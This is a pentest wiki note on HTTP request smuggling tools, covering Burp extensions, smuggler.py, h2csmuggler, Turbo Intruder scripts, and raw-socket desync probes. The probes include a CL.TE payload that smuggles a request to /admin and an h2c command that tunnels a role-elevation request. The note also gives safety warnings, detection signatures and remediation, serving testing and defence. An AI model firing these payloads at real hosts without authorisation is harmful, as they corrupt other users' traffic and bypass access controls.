# Request Smuggling Tooling

Desync work is byte-exact, so the first job of any smuggling tool is to stop being helpful — every tool below exists because normal HTTP clients repair the malformed framing that is the entire payload.

> [!warning] Authorised use only
> These tools send requests that corrupt other users' traffic by design. `smuggler.py` and Burp's HTTP Request Smuggler will happily fire dozens of desync probes at a production host and wedge its connection pool. Run them only against systems you own or hold **explicit written authorisation** to test, with request smuggling named in scope, at low concurrency, in an agreed window. Read [[Detecting-Request-Smuggling]] before pointing any of these at a live target.

> [!note] Verification status of the flags on this page
> `curl` (8.20.0), `openssl` (3.6.3), `ncat` and `socat` were confirmed present on the authoring host with `command -v`, and their behaviour below reflects real local output. **`smuggler.py`, `h2csmuggler` and Turbo Intruder are not installed here** — their flags and scripts are quoted verbatim from the projects' own README and example files as published on GitHub, not from locally executed `-h` output. Re-check against your installed version before relying on a flag.

---

## Overview

| Tool | Role | Protocol | Automation |
| --- | --- | --- | --- |
| **Burp Repeater** | Hand-crafting and single-connection pipelining | HTTP/1.1 + HTTP/2 | Manual |
| **HTTP Request Smuggler** (BApp) | Automated desync discovery and exploit generation | HTTP/1.1 + HTTP/2 downgrade | Full |
| **Turbo Intruder** (BApp) | High-rate delivery, the single-packet attack, custom desync scripts | HTTP/1.1 + HTTP/2 | Scripted |
| **`smuggler.py`** (defparam) | CLI CL/TE mutation fuzzer over raw sockets | HTTP/1.1 | Full |
| **`h2csmuggler`** (BishopFox) | h2c upgrade smuggling detection and exploitation | HTTP/2 cleartext | Full |
| **`openssl s_client` / `ncat`** | Byte-exact manual delivery when everything else normalises | Raw TCP/TLS | None |

Pick by phase: `smuggler.py` and the BApp for discovery, Repeater and raw sockets for understanding what you found, Turbo Intruder for delivery and for anything the other tools cannot express.

---

## Burp Repeater — the manual baseline

Burp will silently repair your payload unless told not to. The four settings that matter:

```text
Repeater menu           >  uncheck "Update Content-Length"
Inspector panel         >  disable automatic header fix-ups
Request view            >  enable "\n" (show non-printable characters) — line endings ARE the payload
Request > protocol      >  force HTTP/1.1 for h1 framing tests; do not let Burp negotiate h2

Tab group send modes (select both tabs > right-click > "Add tabs to group"):
  "Send group in sequence (single connection)"     -> proves the framing discrepancy
  "Send group in sequence (separate connections)"  -> proves the pooled back-end discrepancy
```

Choosing the wrong send mode is the most common reason a genuine vulnerability appears not to reproduce. For HTTP/2 work, enable **"Allow HTTP/2 ALPN override"** and use the raw HTTP/2 message editor so Burp does not reject CR/LF inside header values — see [[HTTP-2-Desync-Attacks]]. Broader proxy usage lives in [[Burp-Suite]].

---

## HTTP Request Smuggler (PortSwigger BApp)

Albinowax's extension is the highest-yield discovery tool for this class and the one that turns a finding into a working exploit. Per the project README it covers:

- "HTTP/1.1 CL.TE and TE.CL desync detection with timeout-based confirmation"
- "HTTP/2 request smuggling including tunneling and header injection attacks"
- "Client-side desync detection for browser-powered attacks"
- "Header smuggling and removal vulnerability detection"
- "Connection state manipulation and pause-based desync techniques"

and uses "root-cause detection of underlying parsing discrepancies" rather than payload signatures, which is why it finds variants no static payload list contains.

```text
Install:   Extensions > BApp Store > "HTTP Request Smuggler"
           (or Extensions > Installed > Add, and load the JAR manually)

Discover:  Right-click a request  >  "Launch Smuggle probe"
           Results appear in the extension's output pane and as scan issues.

Exploit:   Right-click a request that uses chunked encoding
             >  "Launch Smuggle attack"
           Burp opens a Turbo Intruder window pre-loaded with an attack script.
           Edit the `prefix` variable to set the smuggled request.
```

That last step is the important one: the extension hands you a Turbo Intruder script whose `prefix` variable is the smuggled bytes. Everything in [[Exploiting-Request-Smuggling]] — the `/admin` prefix, the comment-capture prefix, the response-queue-poisoning prefix — goes in that variable.

Related extension management is covered in [[Burp-Suite-Extensions]].

---

## `smuggler.py` (defparam)

A standalone Python CLI that opens raw sockets and walks a configurable list of CL/TE mutations, reporting the suspected variant. It is the right first pass across a large scope because it needs no proxy and reads a host list from stdin.

Verbatim usage from the project README:

```text
usage: smuggler.py [-h] [-u URL] [-v VHOST] [-x] [-m METHOD] [-l LOG] [-q]
                   [-t TIMEOUT] [--no-color] [-c CONFIGFILE]

optional arguments:
  -h, --help            show this help message and exit
  -u URL, --url URL     Target URL with Endpoint
  -v VHOST, --vhost VHOST
                        Specify a virtual host
  -x, --exit_early      Exit scan on first finding
  -m METHOD, --method METHOD
                        HTTP method to use (e.g GET, POST) Default: POST
  -l LOG, --log LOG     Specify a log file
  -q, --quiet           Quiet mode will only log issues found
  -t TIMEOUT, --timeout TIMEOUT
                        Socket timeout value Default: 5
  --no-color            Suppress color codes
  -c CONFIGFILE, --configfile CONFIGFILE
                        Filepath to the configuration file of payloads
```

```bash
# Single target (flags quoted from the project README; tool not installed locally)
python3 smuggler.py -u https://target.example/search

# Whole scope from stdin, quiet, stop at the first hit per host, longer timeout
cat hosts.txt | python3 smuggler.py -q -x -t 10 -l smuggler.log

# Different verb and an explicit virtual host behind a shared front-end
python3 smuggler.py -u https://target.example/api -m GET -v api.internal.example
```

> [!caution] `-m` is the HTTP method, not a scan mode
> A widely-copied snippet claims `-m 1` selects "CL.TE/TE.CL detection" and `-m 2` selects "TE obfuscation fuzzing". The tool has no such modes: `-m` takes an HTTP verb and defaults to `POST`. `-m 1` simply sends a request with the method `1`, which most servers answer `400` or `501` — producing a scan that looks clean and finds nothing. Mutation selection is done with `-c` and a payload configuration file, not with `-m`.

`-t` is the lever that matters for accuracy: timing detection depends on a stalled back-end exceeding the socket timeout, so a value below the target's own read timeout produces false negatives, and a very high value makes a large scan take hours. Start at the default `5`, then re-test candidates at `10`.

---

## `h2csmuggler` (BishopFox)

Detects and exploits proxies that forward the hop-by-hop `Upgrade: h2c` handshake to the origin, giving you an HTTP/2 cleartext tunnel that bypasses the front-end entirely. Unlike the CL/TE tools, this one does **not** corrupt other users' requests, which makes it comparatively safe to run.

Verbatim usage from the project README:

```text
usage: h2csmuggler.py [-h] [--scan-list SCAN_LIST] [--threads THREADS]
[--upgrade-only] [-x PROXY] [-i WORDLIST] [-X REQUEST] [-d DATA]
[-H HEADER] [-m MAX_TIME] [-t] [-v] [url]

Detect and exploit insecure forwarding of h2c upgrades.

positional arguments:
  url

optional arguments:
  -h, --help            show this help message and exit
  --scan-list SCAN_LIST
                        list of URLs for scanning
  --threads THREADS     # of threads (for use with --scan-list)
  --upgrade-only        drop HTTP2-Settings from outgoing Connection header
  -x PROXY, --proxy PROXY
                        proxy server to try to bypass
  -i WORDLIST, --wordlist WORDLIST
                        list of paths to bruteforce
  -X REQUEST, --request REQUEST
                        smuggled verb
  -d DATA, --data DATA  smuggled data
  -H HEADER, --header HEADER
                        smuggled headers
  -m MAX_TIME, --max-time MAX_TIME
                        socket timeout in seconds (type: float; default 10)
  -t, --test            test a single proxy server
  -v, --verbose
```

```bash
# Test one edge for insecure h2c upgrade forwarding
./h2csmuggler.py -x https://www.example.com/api/ --test

# Sweep a scope
./h2csmuggler.py --scan-list urls.txt --threads 5

# Exploit: tunnel a request past the edge to an internal path
./h2csmuggler.py -x https://edgeserver -X POST \
  -d '{"user":128457 "role": "admin"}' \
  -H "Content-Type: application/json" \
  http://backend/api/internal/user/permissions
```

Note the shape of that last command: `-x` names the **proxy you are bypassing**, and the positional `url` is the **request you want the origin to serve**. The target URL is not a `-u` flag — a `-u`-style invocation is a copy-paste error that will simply fail to parse.

`--upgrade-only` exists for proxies that strip `HTTP2-Settings` from the `Connection` header but still forward `Upgrade`; try it when a clean run reports no upgrade. Mechanism and the raw handshake bytes are in [[HTTP-2-Desync-Attacks]].

---

## Turbo Intruder and the single-packet attack

Turbo Intruder is a Burp extension that drives requests from a Python (Jython) script, bypassing Burp's own HTTP stack. For smuggling it does two things nothing else does: it delivers a smuggled prefix thousands of times to win the race for a pooled connection, and it implements the **single-packet attack**.

The single-packet attack coalesces many HTTP/2 requests into one TCP packet so they arrive at the server simultaneously regardless of network jitter. Per James Kettle's *Smashing the State Machine*: all headers are sent with `END_STREAM` withheld (or, for requests with bodies, "the headers and all the body data except the final byte"), the connection is warmed with a ping, and the withheld frames are then released together for Nagle's algorithm to batch into a single packet — making "20-30 requests arrive at the server simultaneously". It matters here because desync exploitation is a race against legitimate traffic for the poisoned connection, and it is the standard technique for [[Race-Conditions-and-TOCTOU]] work too.

The canonical script, verbatim from the project's `resources/examples/race-single-packet-attack.py`:

```python
def queueRequests(target, wordlists):

    # if the target supports HTTP/2, use engine=Engine.BURP2 to trigger the single-packet attack
    # if they only support HTTP/1, use Engine.THREADED or Engine.BURP instead
    # for more information, check out https://portswigger.net/research/smashing-the-state-machine
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )

    # the 'gate' argument withholds part of each request until openGate is invoked
    # if you see a negative timestamp, the server responded before the request was complete
    for i in xrange(20):
        engine.queue(target.req, gate='race1')

    # once every 'race1' tagged request has been queued
    # invoke engine.openGate() to send them in sync
    engine.openGate('race1')


def handleResponse(req, interesting):
    table.add(req)
```

The API pieces you will reuse, again verbatim from the project's `default.py`:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False,
                           engine=Engine.THREADED
                           )

    for x in xrange(10, 20):
        engine.queue(target.req, x)

    for word in open('/usr/share/dict/words'):
        engine.queue(target.req, word.rstrip())


def handleResponse(req, interesting):
    table.add(req)
```

For smuggling specifically:

- Use `concurrentConnections=1` so every request lands on the same connection and your prefix is not wasted on a fresh one.
- `pipeline=True` with `requestsPerConnection` above 1 is what actually pipelines the attack request and the follow-up onto one socket for an HTTP/1.1 desync.
- `Engine.THREADED` or `Engine.BURP` for HTTP/1.1 framing work; `Engine.BURP2` only for HTTP/2 and the single-packet attack.
- When HTTP Request Smuggler generates an attack script for you, it exposes the smuggled bytes as a `prefix` variable — edit that rather than rewriting `queueRequests`.

Turbo Intruder's script variables are Jython 2.7, hence `xrange` rather than `range`.

---

## Raw sockets — `openssl s_client` and `ncat`

When every tool in the chain insists on repairing your headers, write the bytes yourself. Use `printf`, never `echo`: `printf` expands `\r` and `\n` in its format string into real CR LF bytes (confirmed locally with `xxd` — `0d 0a`), whereas `echo` emits the backslashes literally and the server sees a malformed request.

```bash
# TLS target — byte-exact CL.TE probe, no normalisation anywhere in the path
printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX' \
  | openssl s_client -quiet -connect target.example:443 -servername target.example

# Plaintext target
printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX' \
  | ncat target.example 80

# Keep the connection open long enough to send a SECOND request down it,
# which is what actually demonstrates the desync.
{ printf 'POST / HTTP/1.1\r\nHost: target.example\r\nContent-Length: 80\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.example\r\nContent-Length: 10\r\n\r\nx='
  sleep 1
  printf 'GET / HTTP/1.1\r\nHost: target.example\r\n\r\n'
  sleep 5
} | openssl s_client -quiet -connect target.example:443 -servername target.example
```

`curl` cannot do this. It normalises `Transfer-Encoding` and recomputes `Content-Length`, so it can never emit the conflicting pair that constitutes the payload. It remains useful for baselines and timing references only:

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
  -X POST --data 'x=1' https://target.example/search
```

Always recompute any `Content-Length` you change:

```bash
python3 -c 'b="0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.example\r\nContent-Length: 10\r\n\r\nx="; print(len(b))'
```

---

## Impact

Tooling choice is itself a risk decision — these are not equally safe to run.

| Tool | Bystander impact | Notes |
| --- | --- | --- |
| `curl` baselines, Repeater single request | None | Always safe |
| `h2csmuggler --test` | None | Upgrade probe corrupts nothing |
| Repeater timing probe | Stalls one pooled connection | One blocked worker per probe |
| HTTP Request Smuggler probe scan | Many stalled connections | Throttle; can degrade a site |
| `smuggler.py` across a host list | Many stalled connections, per host | Highest accidental-DoS risk on this page |
| Turbo Intruder desync delivery | Corrupts real users' requests at volume | Only with explicit sign-off |
| Response-queue-poisoning harvest | Every user of the connection served the wrong response | Capture evidence and stop |

---

## Detection

Defenders can fingerprint these tools with high confidence, because the requests they emit have no legitimate equivalent.

- **`smuggler.py`** opens raw sockets and cycles a fixed mutation list against one path: a burst of requests to a single endpoint carrying both `Content-Length` and `Transfer-Encoding`, with the `Transfer-Encoding` header name varying across whitespace, casing and duplicate forms, from one source, within seconds.
- **HTTP Request Smuggler** is recognisable by its timeout-confirmation pattern — pairs of requests where the first stalls to the read timeout and the second follows immediately on a new connection — repeated across many endpoints from the site map in a short window.
- **Turbo Intruder with `Engine.BURP2`** produces the single-packet-attack signature: a burst of HTTP/2 streams whose `END_STREAM` frames all arrive in one TCP segment. Alert on many concurrent streams completing within a sub-millisecond window on one connection.
- **`h2csmuggler`** is trivially visible as `Upgrade: h2c` with `Connection: Upgrade, HTTP2-Settings` and an `HTTP2-Settings` header, arriving over cleartext or at an edge that does not offer h2c.
- **Raw-socket delivery** shows up as requests with unusual header ordering, absent `User-Agent`/`Accept`, and LF-only or mixed line endings — no browser or HTTP library produces that shape.
- The tool-independent signal remains the best one: a **per-connection request-count mismatch** between front-end and back-end. See [[Detecting-Request-Smuggling]] for the full defender list.

---

## Remediation

No tool-specific fix exists, because the tools only find what the architecture already permits.

- **Reject ambiguous framing at the first hop** — both `Content-Length` and `Transfer-Encoding`, duplicate framing headers, obfuscated `Transfer-Encoding`, malformed chunk sizes — with `400 Bad Request` and a connection close (RFC 9112 §6.1, §6.3). This makes every discovery tool on this page report clean, truthfully.
- **Normalise every request into one canonical framing before forwarding**, so front-end and back-end cannot reach different conclusions.
- **Never forward hop-by-hop headers.** `Connection`, `Upgrade`, `Keep-Alive`, `TE`, `Trailer` and `Transfer-Encoding` must be consumed at each hop — this alone eliminates `h2csmuggler`'s entire attack surface.
- **Prefer HTTP/2 end to end**; where a downgrade is unavoidable, recompute framing at the downgrade instead of copying client-supplied headers ([[HTTP-2-Desync-Attacks]]).
- **Bound connection reuse and set aggressive back-end read timeouts**, so a stalled worker recycles quickly and a desync affects few victims.
- **Rate-limit and alarm on malformed-framing requests** rather than merely dropping them — the volume of rejects is the earliest signal that someone is running these tools against you.
- **Run the discovery tools yourself, in staging, in CI.** The BApp and `smuggler.py` are as useful to a defender as to an attacker, and a desync regression introduced by a proxy upgrade is otherwise invisible until someone else finds it.

---

## References

- PortSwigger — [HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler) (extension source and README)
- PortSwigger — [Turbo Intruder](https://github.com/PortSwigger/turbo-intruder) and its [`resources/examples`](https://github.com/PortSwigger/turbo-intruder/tree/master/resources/examples) scripts
- PortSwigger Research — James Kettle, [Smashing the State Machine: The True Potential of Web Race Conditions](https://portswigger.net/research/smashing-the-state-machine) (2023) — the single-packet attack
- defparam — [smuggler.py](https://github.com/defparam/smuggler)
- BishopFox — [h2csmuggler](https://github.com/BishopFox/h2csmuggler) and [h2c Smuggling: Request Smuggling Via HTTP/2 Cleartext](https://bishopfox.com/blog/h2c-smuggling-request-smuggling-via-http-2-cleartext-h2c)
- PortSwigger Web Security Academy — [Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- RFC 9112 — HTTP/1.1 (§6 message body length, §7.6.1 hop-by-hop connection options)

## Related

- [[HTTP-Request-Smuggling]] — the hub note; the framing root cause every tool here is probing for.
- [[Detecting-Request-Smuggling]] — the manual methodology these tools automate, and its safety rules.
- [[Exploiting-Request-Smuggling]] — the prefixes you paste into Turbo Intruder's `prefix` variable.
- [[HTTP-2-Desync-Attacks]] — the mechanism behind `h2csmuggler` and Burp's downgrade probes.
- [[CL.TE-Request-Smuggling]] — the variant `smuggler.py`'s default mutation set targets first.
- [[TE.TE-Request-Smuggling]] — the header-obfuscation forms `smuggler.py` cycles through.
- [[Browser-Powered-Desync]] — client-side desync, also detected by HTTP Request Smuggler.
- [[Burp-Suite]] — proxy configuration, including the header fix-ups that must be disabled.
- [[Burp-Suite-Extensions]] — installing and managing BApp Store extensions.
- [[Intruder]] — the simpler harvester for reading a poisoned response queue.
- [[Race-Conditions-and-TOCTOU]] — the other major use of Turbo Intruder's single-packet attack.
